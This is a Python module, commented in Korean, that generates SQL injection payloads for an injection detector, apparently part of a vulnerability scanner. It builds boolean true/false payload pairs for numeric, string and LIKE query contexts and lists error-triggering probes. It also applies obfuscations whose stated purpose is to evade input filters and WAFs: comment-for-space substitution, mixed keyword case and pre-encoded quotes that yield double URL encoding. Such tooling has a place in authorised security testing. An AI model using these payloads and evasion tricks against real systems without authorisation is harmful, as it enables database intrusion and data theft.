"""SQLi 페이로드 생성 — 컨텍스트 인식 + 표현 변형(obfuscation).

입력이 SQL 에 들어가는 위치(컨텍스트)마다 뚫는 모양이 다르다:
  - numeric : WHERE id = 1            → 따옴표 불필요 (1 AND 1=1)
  - string  : WHERE name = 'x'        → 따옴표로 문자열을 닫고 조건 추가 (x' AND '1'='1)
  - like    : WHERE name LIKE '%x%'   → 와일드카드(%)+따옴표 닫고 주석으로 뒤 제거

또한 같은 공격을 **다르게 표현**하면 단순 필터(공백/키워드 차단)를 우회할 수 있다.
  - none          : 원형
  - comment_space : 공백을 /**/ 주석으로 치환  (공백 차단 필터 우회)
  - case          : 키워드 대소문자 섞기        (키워드 대소문자 매칭 필터 우회)

detector 는 (컨텍스트 × 표현) 조합을 순서대로 시도하고, 어떤 조합에서 신호가 났는지 기록한다.
"""

from __future__ import annotations

import re
from dataclasses import dataclass
from typing import Callable


@dataclass
class BooleanPair:
    """불리언 기반용 참/거짓 페이로드 쌍."""

    context: str
    true_payload: str
    false_payload: str


# 참/거짓 조건의 여러 표현 — '1=1' 이나 '=' 자체를 막는 필터를 우회하기 위해
# 등가이지만 다른 연산자/구문을 쓰는 형태를 함께 시도한다.
#   숫자 컨텍스트: AND <조건>
_NUMERIC_CONDS = [
    ("1=1", "1=2"),                              # 고전
    ("2>1", "2<1"),                              # '=' 없이 부등호
    ("1<2", "1>2"),
    ("1 LIKE 1", "1 LIKE 2"),                    # LIKE 로 비교
    ("1 BETWEEN 1 AND 1", "1 BETWEEN 3 AND 4"),  # BETWEEN
    ("1 IN (1)", "1 IN (2)"),                    # IN
]
#   문자열 컨텍스트: base' AND <조건>   (뒤 따옴표는 원본 쿼리가 닫음)
_STRING_CONDS = [
    ("'1'='1", "'1'='2"),
    ("'1'<'2", "'1'>'2"),
    ("'1' LIKE '1", "'1' LIKE '2"),
]
#   LIKE 컨텍스트: base%' AND <조건> --   (명시적으로 닫고 주석으로 뒤 제거)
_LIKE_CONDS = [
    ("'1'='1'", "'1'='2'"),
    ("'1'<'2'", "'1'>'2'"),
    ("'1' LIKE '1'", "'1' LIKE '2'"),
]


def boolean_pairs(base: str) -> list[BooleanPair]:
    """기준값(base)으로 컨텍스트별 참/거짓 페이로드 쌍을 생성.

    각 컨텍스트마다 여러 조건 표현('=' 외에 부등호/LIKE/BETWEEN/IN)을 포함해,
    '1=1' 같은 특정 패턴을 막는 필터도 우회를 시도한다.
    """
    pairs: list[BooleanPair] = []
    for t, f in _NUMERIC_CONDS:
        pairs.append(BooleanPair("numeric", f"{base} AND {t}", f"{base} AND {f}"))
    for t, f in _STRING_CONDS:
        pairs.append(BooleanPair("string", f"{base}' AND {t}", f"{base}' AND {f}"))
    for t, f in _LIKE_CONDS:
        pairs.append(BooleanPair("like", f"{base}%' AND {t} -- ", f"{base}%' AND {f} -- "))
    return pairs


def classic_boolean_pairs(base: str) -> list[BooleanPair]:
    """컨텍스트별 고전형(=기반) 쌍 1개씩 — 표현 변형(obfuscation) 적용 대상."""
    tn, fn = _NUMERIC_CONDS[0]
    ts, fs = _STRING_CONDS[0]
    tl, fl = _LIKE_CONDS[0]
    return [
        BooleanPair("numeric", f"{base} AND {tn}", f"{base} AND {fn}"),
        BooleanPair("string", f"{base}' AND {ts}", f"{base}' AND {fs}"),
        BooleanPair("like", f"{base}%' AND {tl} -- ", f"{base}%' AND {fl} -- "),
    ]


# 오류 기반 프로브 (컨텍스트별로 구조를 깨는 문자)
ERROR_PROBES = ["'", '"', "')", "`", "'))"]


def _swap_keyword_case(s: str) -> str:
    """AND/OR/SELECT 등 키워드의 대소문자를 섞어 단순 매칭 필터를 피한다."""
    def repl(m: re.Match) -> str:
        w = m.group(0)
        return "".join(c.upper() if i % 2 else c.lower() for i, c in enumerate(w))

    return re.sub(r"[A-Za-z]{2,}", repl, s)


# 표현 변형(obfuscation) 함수들
#  - double_url_encode: 따옴표를 %27/%22 로 미리 바꿔둠. 요청 시 HTTP 계층이 '%'를
#    한 번 더 인코딩(%25..)해 **이중 인코딩**이 되어, 1차 디코드만 검사하는 WAF 를 우회.
OBFUSCATIONS: dict[str, Callable[[str], str]] = {
    "none": lambda s: s,
    "comment_space": lambda s: s.replace(" ", "/**/"),
    "case": _swap_keyword_case,
    "double_url_encode": lambda s: s.replace("'", "%27").replace('"', "%22"),
}


def obfuscate(payload: str, name: str) -> str:
    return OBFUSCATIONS[name](payload)
